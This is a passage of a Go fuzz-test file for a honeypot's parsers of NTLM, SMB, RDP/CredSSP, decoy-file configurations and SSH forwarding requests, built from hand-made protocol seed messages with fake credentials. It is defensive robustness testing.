// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"bytes"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"go/ast"
	"go/parser"
	"go/token"
	"io"
	"log"
	"os"
	"path/filepath"
	"runtime/debug"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/f0rt1ka/f0-deception-agent/internal/keystore"
)

// Fuzz targets over the parsers that read attacker bytes. Each target calls
// the parser or handler directly, not through guardConn, so a panic reaches
// the fuzzer. Reporters discard what they are given: a target fails only by
// panicking or by not returning.
//
// CI runs every target for 10 seconds (.github/workflows/ci.yml);
// TestEveryFuzzTargetRunsInCI keeps that list in step with this file.

// fuzzInputDeadline is how long one input may take before the target
// counts it as a handler that does not return.
const fuzzInputDeadline = 5 * time.Second

// discardTriggers is the reporter every target uses.
func discardTriggers(Trigger) {}

// quietLog silences the package's log output for the target's lifetime:
// the handlers log every connection, which would bury the fuzzer's own
// output and slow it down.
func quietLog(f *testing.F) {
	prev := log.Writer()
	log.SetOutput(io.Discard)
	f.Cleanup(func() { log.SetOutput(prev) })
}

// runToCompletion runs fn and fails the input if fn panics or does not
// return within fuzzInputDeadline. The panic is re-raised as a failure
// carrying the handler's own stack.
func runToCompletion(t *testing.T, fn func()) {
	t.Helper()
	type outcome struct {
		panicked bool
		value    interface{}
		stack    []byte
	}
	done := make(chan outcome, 1)
	go func() {
		defer func() {
			if v := recover(); v != nil {
				done <- outcome{panicked: true, value: v, stack: debug.Stack()}
				return
			}
			done <- outcome{}
		}()
		fn()
	}()
	select {
	case o := <-done:
		if o.panicked {
			t.Fatalf("panic: %v\n%s", o.value, o.stack)
		}
	case <-time.After(fuzzInputDeadline):
		t.Fatalf("handler did not return within %s", fuzzInputDeadline)
	}
}

// spnegoNegTokenInit wraps an NTLM token in a GSS-API SPNEGO NegTokenInit
// (RFC 4178) offering NTLMSSP, as SMB and CredSSP clients send it.
func spnegoNegTokenInit(tok []byte) []byte {
	mechTypes := derTLV(0xa0, derTLV(0x30, ntlmOID))
	mechToken := derTLV(0xa2, derTLV(0x04, tok))
	init := derTLV(0xa0, derTLV(0x30, append(mechTypes, mechToken...)))
	return derTLV(0x60, append(spnegoOID, init...))
}

// spnegoNegTokenResp wraps an NTLM token in a SPNEGO NegTokenResp, the
// shape a client's AUTHENTICATE arrives in.
func spnegoNegTokenResp(tok []byte) []byte {
	return derTLV(0xa1, derTLV(0x30, derTLV(0xa2, derTLV(0x04, tok))))
}

// ntlmAuthenticateMessage is an NTLM AUTHENTICATE (MS-NLMP 2.2.1.3): a
// 64-byte fixed part of length/offset fields, then the payloads. Names are
// UTF-16LE. The responses are plainly fake filler, not real hashes.
func ntlmAuthenticateMessage(domain, user, host string, lm, nt []byte) []byte {
	const fixed = 64
	payloads := [][]byte{lm, nt, utf16Encode(domain), utf16Encode(user), utf16Encode(host)}
	msg := append([]byte(nil), ntlmMagic...)
	msg = binary.LittleEndian.AppendUint32(msg, ntlmTypeAuthenticate)
	off := fixed
	for _, p := range payloads {
		msg = binary.LittleEndian.AppendUint16(msg, uint16(len(p)))
		msg = binary.LittleEndian.AppendUint16(msg, uint16(len(p)))
		msg = binary.LittleEndian.AppendUint32(msg, uint32(off))
		off += len(p)
	}
	msg = append(msg, make([]byte, 8)...) // EncryptedRandomSessionKey: empty
	msg = binary.LittleEndian.AppendUint32(msg, ntlmNegotiateUnicode|ntlmNegotiateNTLM)
	for _, p := range payloads {
		msg = append(msg, p...)
	}
	return msg
}

// ntlmv2Authenticate is an AUTHENTICATE carrying an NTLMv2-sized response.
func ntlmv2Authenticate() []byte {
	return ntlmAuthenticateMessage("CORP", "alice", "WS01",
		make([]byte, 24), []byte(strings.Repeat("v2-response-filler-", 3)))
}

// ntlmv1Authenticate is an AUTHENTICATE with 24-byte responses, which
// HashcatLine renders in the NTLMv1 layout.
func ntlmv1Authenticate() []byte {
	return ntlmAuthenticateMessage("CORP", "bob", "WS02",
		[]byte(strings.Repeat("l", 24)), []byte(strings.Repeat("n", 24)))
}

// smb1Header is a 32-byte SMB1 header (MS-CIFS 2.2.3.1) for a request.
func smb1Header(command byte, flags2 uint16) []byte {
	h := make([]byte, 32)
	copy(h[0:4], "\xffSMB")
	h[4] = command
	h[9] = 0x18 // Flags: CASE_INSENSITIVE | CANONICALIZED_PATHS
	binary.LittleEndian.PutUint16(h[10:12], flags2)
	binary.LittleEndian.PutUint16(h[26:28], 0xfeff) // PIDLow
	binary.LittleEndian.PutUint16(h[30:32], 1)      // MID
	return h
}

const (
	smb1Flags2Unicode     = 0x8000
	smb1Flags2Status32    = 0x4000
	smb1Flags2ExtSecurity = 0x0800
	smb1Flags2LongNames   = 0x0001
)

// smb1NegotiateRequest offers the dialect list TestSelectDialect uses.
func smb1NegotiateRequest(flags2 uint16) []byte {
	var dialects []byte
	for _, d := range []string{
		"PC NETWORK PROGRAM 1.0", "LANMAN1.0", "Windows for Workgroups 3.1a",
		"LM1.2X002", "LANMAN2.1", "NT LM 0.12",
	} {
		dialects = append(dialects, 0x02)
		dialects = append(dialects, d...)
		dialects = append(dialects, 0)
	}
	msg := append(smb1Header(smb1CmdNegotiate, flags2), 0) // WordCount 0
	msg = binary.LittleEndian.AppendUint16(msg, uint16(len(dialects)))
	return append(msg, dialects...)
}

// smb1SessionSetupExtended is a Session Setup AndX request with extended
// security (WordCount 12: the MS-SMB extended-security form of the MS-CIFS
// SMB_COM_SESSION_SETUP_ANDX request).
func smb1SessionSetupExtended(secBlob []byte) []byte {
	msg := smb1Header(smb1CmdSessionSetup,
		smb1Flags2Unicode|smb1Flags2Status32|smb1Flags2ExtSecurity|smb1Flags2LongNames)
	msg = append(msg, 12)                               // WordCount
	msg = append(msg, 0xff, 0x00, 0x00, 0x00)           // AndX: none
	msg = binary.LittleEndian.AppendUint16(msg, 0xffff) // MaxBufferSize
	msg = binary.LittleEndian.AppendUint16(msg, 2)      // MaxMpxCount
	msg = binary.LittleEndian.AppendUint16(msg, 1)      // VcNumber
	msg = binary.LittleEndian.AppendUint32(msg, 0)      // SessionKey
	msg = binary.LittleEndian.AppendUint16(msg, uint16(len(secBlob)))
	msg = binary.LittleEndian.AppendUint32(msg, 0)          // Reserved
	msg = binary.LittleEndian.AppendUint32(msg, 0x800000d4) // Capabilities
	msg = binary.LittleEndian.AppendUint16(msg, uint16(len(secBlob)))
	return append(msg, secBlob...)
}

// smb1SessionSetupLegacy is a Session Setup AndX request without extended
// security (WordCount 13, the MS-CIFS NT LM 0.12 form): ANSI and Unicode password
// fields, then account, domain and native strings, all ASCII here.
func smb1SessionSetupLegacy() []byte {
	ansiPwd := []byte(strings.Repeat("a", 24))
	uniPwd := []byte(strings.Repeat("u", 24))
	data := append(append([]byte(nil), ansiPwd...), uniPwd...)
	for _, s := range []string{"alice", "WORKGROUP", "Unix", "Samba"} {
		data = append(data, s...)
		data = append(data, 0)
	}
	msg := smb1Header(smb1CmdSessionSetup, smb1Flags2LongNames)
	msg = append(msg, 13)                               // WordCount
	msg = append(msg, 0xff, 0x00, 0x00, 0x00)           // AndX: none
	msg = binary.LittleEndian.AppendUint16(msg, 0xffff) // MaxBufferSize
	msg = binary.LittleEndian.AppendUint16(msg, 2)      // MaxMpxCount
	msg = binary.LittleEndian.AppendUint16(msg, 1)      // VcNumber
	msg = binary.LittleEndian.AppendUint32(msg, 0)      // SessionKey
	msg = binary.LittleEndian.AppendUint16(msg, uint16(len(ansiPwd)))
	msg = binary.LittleEndian.AppendUint16(msg, uint16(len(uniPwd)))
	msg = binary.LittleEndian.AppendUint32(msg, 0)          // Reserved
	msg = binary.LittleEndian.AppendUint32(msg, 0x000000d4) // Capabilities
	msg = binary.LittleEndian.AppendUint16(msg, uint16(len(data)))
	return append(msg, data...)
}

func concat(parts ...[]byte) []byte {
	var out []byte
	for _, p := range parts {
		out = append(out, p...)
	}
	return out
}

func FuzzNTLMParse(f *testing.F) {
	f.Add(ntlmNegotiateMessage())
	f.Add(ntlmv2Authenticate())
	f.Add(ntlmv1Authenticate())
	f.Add(spnegoNegTokenInit(ntlmNegotiateMessage()))
	f.Add(spnegoNegTokenResp(ntlmv2Authenticate()))

	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			IsNegotiate(data)
			IsAuthenticate(data)
			msg := findNTLMBlob(data)
			if msg == nil {
				return
			}
			if auth, err := ParseAuthenticate(msg); err == nil {
				// A line has exactly the five separators of its six fields
				// and nothing that could end it early.
				if line := HashcatLine(auth); line != "" &&
					(strings.Count(line, ":") != 5 || strings.ContainsAny(line, "\r\n\x00\x7f")) {
					t.Errorf("malformed hashcat line %q", line)
				}
			}
		})
	})
}

// FuzzDER walks derRead over its own rest until it refuses or the input is
// spent; every read consumes at least the two header bytes.
func FuzzDER(f *testing.F) {
	f.Add(spnegoServerInit())
	f.Add(spnegoChallenge(ntlmv2Authenticate()))
	f.Add(spnegoNegTokenInit(ntlmNegotiateMessage()))
	f.Add([]byte{0x30, 0x82, 0xff, 0xff})
	f.Add([]byte{0x30, 0x81, 0x01, 0x00, 0x04, 0x00})

	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			rest := data
			for steps := 1; ; steps++ {
				if steps > len(data)+1 {
					t.Errorf("derRead ran %d times over %d bytes", steps, len(data))
					return
				}
				_, content, next, ok := derRead(rest)
				if !ok {
					return
				}
				if len(content) > len(rest) || len(next) >= len(rest) {
					t.Errorf("derRead returned %d content and %d rest bytes from %d", len(content), len(next), len(rest))
					return
				}
				if len(next) == 0 {
					return
				}
				rest = next
			}
		})
	})
}

func FuzzSMBFraming(f *testing.F) {
	quietLog(f)
	negotiate := smb2NegotiateRequest()
	setup := smb2SessionSetupRequest(ntlmNegotiateMessage())
	f.Add(netbiosFrame(negotiate))
	f.Add(setup) // direct TCP: no NetBIOS header
	f.Add(concat(setup, negotiate))
	f.Add(concat(netbiosFrame(negotiate), netbiosFrame(setup)))
	f.Add(smb1NegotiateRequest(smb1Flags2ExtSecurity | smb1Flags2LongNames))
	f.Add(chain(smb2Req(0x0005, 10, 7, 3, make([]byte, 57)), smb2Req(0x0008, 11, 7, 3, make([]byte, 49))))

	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			_, _ = truncateToFirstMessage(data)

			// A frame splits into at most smb2MaxCompound commands of 64
			// bytes or more, each a piece of the frame in order.
			if reqs, ok := parseSMB2Frame(data); ok {
				if len(reqs) == 0 || len(reqs) > smb2MaxCompound {
					t.Fatalf("%d commands", len(reqs))
				}
				total := 0
				for _, r := range reqs {
					if len(r.Msg) < 64 {
						t.Fatalf("a %d-byte command", len(r.Msg))
					}
					total += len(r.Msg)
				}
				if total > len(data) {
					t.Fatalf("%d bytes of commands from a %d-byte frame", total, len(data))
				}
			}

			tr := newSMBTransport(newScriptConn(data))
			if _, err := tr.readHead(); err != nil {
				return
			}
			// Every successful read consumes input, so this ends when the
			// script runs out.
			for {
				if _, err := tr.readMsg(time.Second); err != nil {
					return
				}
			}
		})
	})
}

func FuzzSMB1Conn(f *testing.F) {
	quietLog(f)
	ext := smb1NegotiateRequest(smb1Flags2Unicode | smb1Flags2Status32 | smb1Flags2ExtSecurity | smb1Flags2LongNames)
	legacy := smb1NegotiateRequest(smb1Flags2LongNames)
	f.Add(netbiosFrame(ext))
	f.Add(concat(
		netbiosFrame(ext),
		netbiosFrame(smb1SessionSetupExtended(spnegoNegTokenInit(ntlmNegotiateMessage()))),
		netbiosFrame(smb1SessionSetupExtended(spnegoNegTokenResp(ntlmv2Authenticate()))),
	))
	f.Add(concat(netbiosFrame(legacy), netbiosFrame(smb1SessionSetupLegacy())))
	f.Add(concat(netbiosFrame(smb1NegotiateRequest(smb1Flags2LongNames|smb1Flags2Unicode)),
		netbiosFrame(smb1LegacySetup(smb1Flags2LongNames|smb1Flags2Unicode, 13,
			make([]byte, 24), make([]byte, 24), "alice", "WORKGROUP", "Unix", "Samba"))))
	f.Add(ext) // direct TCP
	if fixture, err := os.ReadFile(smb1FixtureLegacy); err == nil {
		f.Add(fixture)
	} else {
		f.Fatal(err)
	}
	// An SMB1 negotiate that offers SMB2, answered in SMB2 when a share is
	// configured, then the SMB2 session.
	f.Add(concat(
		netbiosFrame(smb1NegotiateDialects("NT LM 0.12", "SMB 2.002", "SMB 2.???")),
		netbiosFrame(smb2NegotiateReq(1, 0x0202, 0x0210)),
		netbiosFrame(smb2SessionSetupReq(2, 0, spnegoNegTokenInit(ntlmNegotiateMessage())))))
	f.Add(concat(
		netbiosFrame(smb1NegotiateDialects("NT LM 0.12", "SMB 2.002")),
		netbiosFrame(smb2SessionSetupReq(1, 0, spnegoNegTokenInit(ntlmNegotiateMessage())))))

	id := Resolve(map[string]interface{}{"agent_hostname": "fuzzhost"}, "smb")
	share := smbConfig{Share: "Finance", FS: ParseDecoyFiles(nil)}
	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			handleSMBConn(newScriptConn(data), "tok", id, smbConfig{}, discardTriggers)
			handleSMBConn(newScriptConn(data), "tok", id, share, discardTriggers)
		})
	})
}

func FuzzSMB2Conn(f *testing.F) {
	quietLog(f)
	negotiate := smb2NegotiateRequest()
	f.Add(netbiosFrame(negotiate))
	f.Add(concat(netbiosFrame(negotiate),
		netbiosFrame(smb2SessionSetupRequest(ntlmNegotiateMessage()))))
	f.Add(concat(netbiosFrame(negotiate),
		netbiosFrame(smb2SessionSetupRequest(spnegoNegTokenInit(ntlmNegotiateMessage()))),
		netbiosFrame(smb2SessionSetupRequest(spnegoNegTokenResp(ntlmv2Authenticate())))))
	f.Add(negotiate) // direct TCP
	// The guest session, then a command it does not serve yet, and the
	// same as one compound frame.
	session := concat(
		netbiosFrame(smb2NegotiateReq(0, 0x0202, 0x0210)),
		netbiosFrame(smb2SessionSetupReq(1, 0, spnegoNegTokenInit(ntlmNegotiateMessage()))),
		netbiosFrame(smb2SessionSetupReq(2, 0x0000100000000001, spnegoNegTokenResp(ntlmv2Authenticate()))))
	f.Add(concat(session, netbiosFrame(smb2Req(0x0003, 3, 0x0000100000000001, 0, make([]byte, 8)))))
	f.Add(concat(session, netbiosFrame(chain(
		smb2Req(0x0005, 3, 0x0000100000000001, 1, make([]byte, 57)),
		smb2Req(0x0008, 4, 0x0000100000000001, 1, make([]byte, 49))))))

	// smbclient listing the share, fetching a file and refused a put
	// (TestSMBRealClientSmbclient), which reaches the share when the ids
	// count as they did when it was recorded.
	fixture, err := os.ReadFile(smbFixtureLsGetPut)
	if err != nil {
		f.Fatal(err)
	}
	f.Add(fixture)

	saved := smbNewID
	f.Cleanup(func() { smbNewID = saved })
	id := Resolve(map[string]interface{}{"agent_hostname": "fuzzhost"}, "smb")
	share := smbclientShare()
	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			handleSMBConn(newScriptConn(data), "tok", id, smbConfig{}, discardTriggers)
			smbNewID = countingSMBIDs()
			handleSMBConn(newScriptConn(data), "tok", id, share, discardTriggers)
		})
	})
}

// smb2SessionPrelude is FuzzSMB2Session's fixed start: NEGOTIATE, both
// SESSION_SETUPs, TREE_CONNECT to the share (tree 1), CREATE of the root
// and of notes.txt, with smbNewID counting from testSessionID.
func smb2SessionPrelude() []byte {
	var prelude []byte
	for _, fr := range guestSession(ntlmv2Authenticate()) {
		prelude = append(prelude, netbiosFrame(fr)...)
	}
	prelude = append(prelude, netbiosFrame(treeConnectReq(3, `\\h\Finance`))...)
	prelude = append(prelude, netbiosFrame(createReq(4, 1, "", readAccess, 1, 0x01))...)
	return append(prelude, netbiosFrame(openReq(5, 1, "notes.txt"))...)
}

// smb2PreludeHandle is the FileId of the prelude's nth open (1 the root,
// 2 notes.txt): persistent n, volatile the id counter after the session's.
func smb2PreludeHandle(n uint64) [16]byte {
	var id [16]byte
	binary.LittleEndian.PutUint64(id[0:8], n)
	binary.LittleEndian.PutUint64(id[8:16], testSessionID+n)
	return id
}

// smb2FuzzShare is the share FuzzSMB2Session serves: three files.
func smb2FuzzShare() smbConfig {
	return smbConfig{Share: "Finance", FS: ParseDecoyFiles(map[string]interface{}{"files": []interface{}{
		map[string]interface{}{"name": "notes.txt", "text": "quarterly figures\n"},
		map[string]interface{}{"name": "Passwords.txt", "text": "hunter2-ish"},
		map[string]interface{}{"name": "backup.bin", "data": "AAECAwQFBgcICQ==", "artifact_of": "k7m2p9q4r8"},
	}})}
}

// countingSMBIDs makes smbNewID count from testSessionID, afresh.
func countingSMBIDs() func() uint64 {
	next := uint64(testSessionID)
	return func() uint64 { next++; return next - 1 }
}

// The fuzz target's prelude reaches the share: a READ of its file handle
// after it is served.
func TestFuzzSMB2SessionPreludeOpensItsHandles(t *testing.T) {
	saved := smbNewID
	t.Cleanup(func() { smbNewID = saved })
	smbNewID = countingSMBIDs()
	in := concat(smb2SessionPrelude(), netbiosFrame(readReq(6, 1, smb2PreludeHandle(2), 0, 100)))
	conn := newScriptConn(in)
	handleSMBConn(conn, "tok", Resolve(nil, "smb"), smb2FuzzShare(), discardTriggers)
	rs := netbiosReplies(t, conn.Written())
	if len(rs) != 7 {
		t.Fatalf("%d replies, want 7", len(rs))
	}
	if r := rs[6]; le32At(r, 8) != 0 || !bytes.Equal(r[80:], []byte("quarterly figures\n")) {
		t.Fatalf("READ after the prelude: status %#x", le32At(r, 8))
	}
}

// FuzzSMB2Session plays smb2SessionPrelude and then the input as the rest
// of the stream: the share's commands with a known session, tree 1 and two
// open handles.
func FuzzSMB2Session(f *testing.F) {
	quietLog(f)
	saved := smbNewID
	f.Cleanup(func() { smbNewID = saved })

	prelude := smb2SessionPrelude()
	root, file := smb2PreludeHandle(1), smb2PreludeHandle(2)
	for _, req := range [][]byte{
		treeConnectReq(6, `\\h\IPC$`),
		openReq(6, 1, "Passwords.TXT"),
		createReq(6, 1, "new.txt", 0x40000000, 5, 0),
		createReq(6, 2, "srvsvc", readAccess, 1, 0),
		readReq(6, 1, file, 0, 65536),
		readReq(6, 1, file, 1<<63, 0xFFFFFFFF),
		readReq(6, 1, root, 0, 1),
		closeReq(6, 1, file, 1),
		writeReq(6, 1, file, []byte("x")),
		setInfoReq(6, 1, file, 1, 13, []byte{1}),
		lockReq(6, 1, file),
		flushReq(6, 1, file),
		ioctlReq(6, 1, 0x00060194, allOnes),
		ioctlReq(6, 1, 0x00140204, allOnes),
		smb2Req(0x000e, 6, testSessionID, 1, make([]byte, 33)),
		smb2Req(0x0010, 6, testSessionID, 1, make([]byte, 41)),
		smb2Req(0x000f, 6, testSessionID, 1, make([]byte, 32)),
		fourByteReq(0x000c, 6, 1),
		fourByteReq(0x000d, 6, 0),
		fourByteReq(0x0004, 6, 1),
		fourByteReq(0x0002, 6, 0),
	} {
		f.Add(netbiosFrame(req))
	}
	f.Add(netbiosFrame(chain(openReq(10, 1, "passwords.txt"),
		related(readReq(11, 1, [16]byte{}, 0, 4096), 80),
		related(closeReq(12, 1, [16]byte{}, 1), 72))))
	f.Add(netbiosFrame(chain(openReq(10, 1, "notes.txt"),
		related(readReq(11, 1, [16]byte{}, 1000, 1), 80),
		related(closeReq(12, 1, [16]byte{}, 0), 72))))
	f.Add(netbiosFrame(chain(openReq(10, 1, "notes.txt"), fourByteReq(0x000c, 11, 1),
		related(readReq(12, 1, [16]byte{}, 0, 4), 80))))
	// Listings and file details: every class, the flags, a pattern, a
	// buffer that holds part of an entry, and a CREATE with its QUERY_INFO
	// and CLOSE as one chain.
	for _, req := range [][]byte{
		queryDirReq(6, 1, root, 0x25, 0, "*", 65536),
		queryDirReq(6, 1, root, 0x25, 0x13, "*.txt", 65536),
		queryDirReq(6, 1, root, 0x03, 0x02, "<.t>t", 108),
		queryDirReq(6, 1, root, 0x0c, 0, `notes"txt`, 30),
		queryDirReq(6, 1, file, 0x01, 0, "", 65536),
		queryInfoReq(6, 1, file, 1, 18, 101),
		queryInfoReq(6, 1, root, 1, 22, 1024),
		queryInfoReq(6, 1, file, 1, 21, 1024),
		queryInfoReq(6, 1, root, 2, 5, 14),
		queryInfoReq(6, 1, root, 2, 7, 1024),
	} {
		f.Add(netbiosFrame(req))
	}
	f.Add(netbiosFrame(chain(openReq(10, 1, "notes.txt"),
		related(queryInfoReq(11, 1, [16]byte{}, 1, 34, 1024), 88),
		related(closeReq(12, 1, [16]byte{}, 0), 72))))
	f.Add(netbiosFrame(chain(createReq(10, 1, "", readAccess, 1, 0x01),
		related(queryDirReq(11, 1, [16]byte{}, 0x25, 0, "*", 65536), 72),
		related(queryDirReq(12, 1, [16]byte{}, 0x25, 0, "*", 65536), 72))))
	f.Add(netbiosFrame(chain(treeConnectReq(10, `\\h\Finance`),
		related(openReq(11, 0, "notes.txt"), 0),
		related(readReq(12, 0, [16]byte{}, 0, 4096), 80))))

	id := Resolve(map[string]interface{}{"agent_hostname": "fuzzhost"}, "smb")
	share := smb2FuzzShare()
	f.Fuzz(func(t *testing.T, data []byte) {
		// The same ids for every input, so that the seeds' handles name
		// the prelude's opens.
		smbNewID = countingSMBIDs()
		runToCompletion(t, func() {
			handleSMBConn(newScriptConn(concat(prelude, data)), "tok", id, share, discardTriggers)
		})
	})
}

func FuzzRDPConn(f *testing.F) {
	quietLog(f)
	saved := rdpTLSPause
	rdpTLSPause = 0
	f.Cleanup(func() { rdpTLSPause = saved })

	for _, seed := range rdpFuzzSeeds() {
		f.Add(seed)
	}
	f.Add([]byte{0x03, 0x00, 0x00, 0x0b})

	// One certificate for the whole run, as RDPSensor.Start makes one per
	// sensor generation: an NLA request then reaches the TLS handshake.
	id := Resolve(map[string]interface{}{"agent_hostname": "fuzzhost"}, "rdp")
	cert, err := newRDPCert(keystore.Memory(), "rdp-3389.pem", id, time.Now)
	if err != nil {
		f.Fatal(err)
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			handleRDPConn(newScriptConn(data), "tok", id, cert, discardTriggers)
		})
	})
}

// rdpFuzzSeeds are Connection Requests in the standard layout: with and
// without a cookie, a routing token or a negotiation request, each
// protocol choice, and a correlation structure after the request.
func rdpFuzzSeeds() [][]byte {
	correlation := append(rdpNegReq(0x08, 0x3), 0x06, 0x00, 36, 0x00)
	correlation = append(correlation, make([]byte, 32)...)
	return [][]byte{
		rdpCRBytes("alice", 0x0, true),
		rdpCRBytes("alice", 0x2, true),
		rdpCRBytes("alice", 0xb, true),
		rdpCRBytes("", 0x1, true),
		rdpCRBytes("", 0x3, true),
		rdpCRBytes("alice", 0, false),
		rdpCRWithVariablePart(append([]byte("Cookie: msts=3640205228.15629.0000\r\n"), rdpNegReq(0, 0x2)...)),
		rdpCRWithVariablePart(append([]byte("Cookie: mstshash=alice\r\n"), correlation...)),
	}
}

func FuzzRDPConnectionRequest(f *testing.F) {
	for _, seed := range rdpFuzzSeeds() {
		f.Add(seed)
	}
	f.Add(rdpCRWithVariablePart([]byte("Cookie: mstshash=alice")))
	f.Fuzz(func(t *testing.T, data []byte) {
		req, ok := parseRDPConnectionRequest(data)
		if !ok {
			return
		}
		if len(req.CookieUser) > rdpMaxCookieUser {
			t.Fatalf("CookieUser is %d bytes", len(req.CookieUser))
		}
		for i := 0; i < len(req.CookieUser); i++ {
			if c := req.CookieUser[i]; c < 0x20 || c > 0x7e {
				t.Fatalf("CookieUser byte %d is %#x", i, c)
			}
		}
		if !req.HasNegReq && req.Protocols != 0 {
			t.Fatalf("protocols %#x without a negotiation request", req.Protocols)
		}
	})
}

func FuzzTSRequest(f *testing.F) {
	f.Add(buildTSRequestToken(6, ntlmNegotiateMessage()))
	f.Add(buildTSRequestToken(2, spnegoNegTokenInit(ntlmNegotiateMessage())))
	f.Add(tsRequestWithPubKeyAuth(6, spnegoNegTokenResp(ntlmv2Authenticate())))
	f.Add(buildTSRequestError(6, 0xC000006D))
	// Whatever parseTSRequest accepts, the builder renders its fields
	// again, and they parse back the same: a version of one positive DER
	// byte and a token, or none. An input longer than any TSRequest the
	// sensor reads is not rebuilt: its token can fill a 0xffff length, and
	// with the version added the rebuilt request would not fit one.
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) > tsRequestMax+4 {
			return
		}
		req, ok := parseTSRequest(data)
		if !ok || req.NegoToken == nil || req.Version < 0 || req.Version > 0x7f {
			return
		}
		again, ok := parseTSRequest(buildTSRequestToken(req.Version, req.NegoToken))
		if !ok || again.Version != req.Version || !bytes.Equal(again.NegoToken, req.NegoToken) || again.NegoToken == nil {
			t.Fatalf("parsed %+v, re-encoded and parsed %+v (%v)", req, again, ok)
		}
	})
}

// FuzzRDPCredSSP drives the CredSSP handler past the TLS layer over the
// package's in-memory connection.
func FuzzRDPCredSSP(f *testing.F) {
	quietLog(f)
	f.Add(credSSPConversation(6, false))
	f.Add(credSSPConversation(6, true))
	f.Add(credSSPConversation(2, true))
	f.Add(buildTSRequestToken(6, spnegoNegTokenInit([]byte{0x60, 0x03, 0x06, 0x01, 0x00})))
	fixture, err := os.ReadFile(rdpFixtureCredSSP)
	if err != nil {
		f.Fatal(err)
	}
	f.Add(fixture)

	id := Resolve(map[string]interface{}{"agent_hostname": "fuzzhost"}, "rdp")
	f.Fuzz(func(t *testing.T, data []byte) {
		runToCompletion(t, func() {
			handleRDPCredSSP(newScriptConn(data), "tok", id, discardTriggers)
		})
	})
}

func FuzzDecoyFiles(f *testing.F) {
	quietLog(f)
	f.Add([]byte(`{"agent_id":"a","files":[{"name":"notes.txt","text":"hello"},{"name":"doc.docx","data":"AQID","artifact_of":"abc23456","modified":"2025-01-02T03:04:05Z"}]}`))
	f.Add([]byte(`{"files":[{"name":"NOTES.txt","text":"x"},{"name":"notes.TXT","text":"y"},{"name":"a/b","text":"z"},{"name":"both","text":"x","data":"eA=="}]}`))
	f.Add([]byte(`{"files":"notes.txt"}`))
	f.Add([]byte(`{"files":[1,2,null,{"name":5}]}`))
	// A token's file with the SHA-256 of its bytes (01 02 03), with a wrong
	// one, with one and no bytes, and text that names a hash or a token.
	// The hashes are computed: the repository is scanned for hash-like
	// literals.
	sum := sha256.Sum256([]byte{1, 2, 3})
	good, zero := hex.EncodeToString(sum[:]), strings.Repeat("0", 64)
	for _, seed := range []string{
		`{"files":[{"name":"a.bin","data":"AQID","artifact_of":"abc23456","sha256":"` + good + `"}]}`,
		`{"files":[{"name":"a.bin","data":"AQID","artifact_of":"abc23456","sha256":"` + zero + `"}]}`,
		`{"files":[{"name":"a.bin","artifact_of":"abc23456","sha256":"` + good + `"}]}`,
		`{"files":[{"name":"a.txt","text":"x","sha256":"` + good + `"},{"name":"b.txt","text":"x","artifact_of":"abc23456"}]}`,
		// Two entries under one name, ignoring case: the parser keeps the
		// first it accepts, which need not be the first or the last.
		`{"files":[{"name":"a.bin","data":"AQID"},{"name":"A.bin","data":"AQID","sha256":"` + zero + `"}]}`,
		`{"files":[{"name":"a.bin","data":"AQID","sha256":"` + zero + `"},{"name":"A.bin","data":"AQID"}]}`,
	} {
		f.Add([]byte(seed))
	}

	f.Fuzz(func(t *testing.T, data []byte) {
		var cfg map[string]interface{}
		if json.Unmarshal(data, &cfg) != nil {
			return
		}
		var fs *DecoyFS
		runToCompletion(t, func() { fs = ParseDecoyFiles(cfg) })
		if fs.Len() > maxDecoyFiles || fs.Len() != len(fs.Files()) {
			t.Fatalf("Len() = %d with %d files", fs.Len(), len(fs.Files()))
		}
		// What the entries under each name (ASCII case ignored) say of their
		// hash. The parser keeps the first entry under a name that it
		// accepts, which need not be the first or the last, so a kept file
		// must match one of them: one without a sha256, or one whose sha256
		// its bytes hash to.
		type claims struct {
			unhashed bool
			hashes   []interface{}
		}
		named := map[string]*claims{}
		entries, _ := cfg["files"].([]interface{})
		for _, e := range entries {
			m, ok := e.(map[string]interface{})
			if !ok {
				continue
			}
			name, ok := m["name"].(string)
			if !ok {
				continue
			}
			c := named[asciiLower(name)]
			if c == nil {
				c = &claims{}
				named[asciiLower(name)] = c
			}
			if h, has := m["sha256"]; has {
				c.hashes = append(c.hashes, h)
			} else {
				c.unhashed = true
			}
		}
		for _, file := range fs.Files() {
			c := named[asciiLower(file.Name)]
			if c == nil {
				t.Fatalf("kept %s, which no entry names", file.Name)
			}
			sum := sha256.Sum256(file.Data)
			matched := c.unhashed
			for _, h := range c.hashes {
				matched = matched || h == hex.EncodeToString(sum[:])
			}
			if !matched {
				t.Fatalf("%s holds bytes that hash to none of %v", file.Name, c.hashes)
			}
			if !validDecoyName(file.Name) {
				t.Fatalf("kept the name %q", file.Name)
			}
			if len(file.Data) > maxDecoyArtifact {
				t.Fatalf("%s holds %d bytes", file.Name, len(file.Data))
			}
			if got, ok := fs.Lookup(file.Name); !ok || got.Name != file.Name {
				t.Fatalf("Lookup(%q) = %q, %v", file.Name, got.Name, ok)
			}
		}
	})
}

// FuzzSSHForwardTarget reads a forwarding request's payload as each kind
// that names a target; what is reported of it is short and clean.
func FuzzSSHForwardTarget(f *testing.F) {
	kinds := []string{"direct-tcpip", "tcpip-forward", "cancel-tcpip-forward", "streamlocal-forward@openssh.com", "direct-streamlocal@openssh.com", "tun@openssh.com"}
	f.Add(uint8(0), directTCPIPPayload("192.0.2.10", 22))
	f.Add(uint8(1), []byte{0, 0, 0, 9, '1', '2', '7', '.', '0', '.', '0', '.', '1', 0, 0, 0, 0})
	f.Add(uint8(3), []byte{0, 0, 0, 4, '/', 't', 'm', 'p'})
	f.Add(uint8(0), []byte{0xff, 0xff, 0xff, 0xff})
	f.Fuzz(func(t *testing.T, k uint8, payload []byte) {
		var target string
		runToCompletion(t, func() { target = sshForwardTarget(kinds[int(k)%len(kinds)], payload) })
		shown := reportText(target, sshMaxTarget)
		if len(shown) > sshMaxTarget || !utf8.ValidString(shown) {
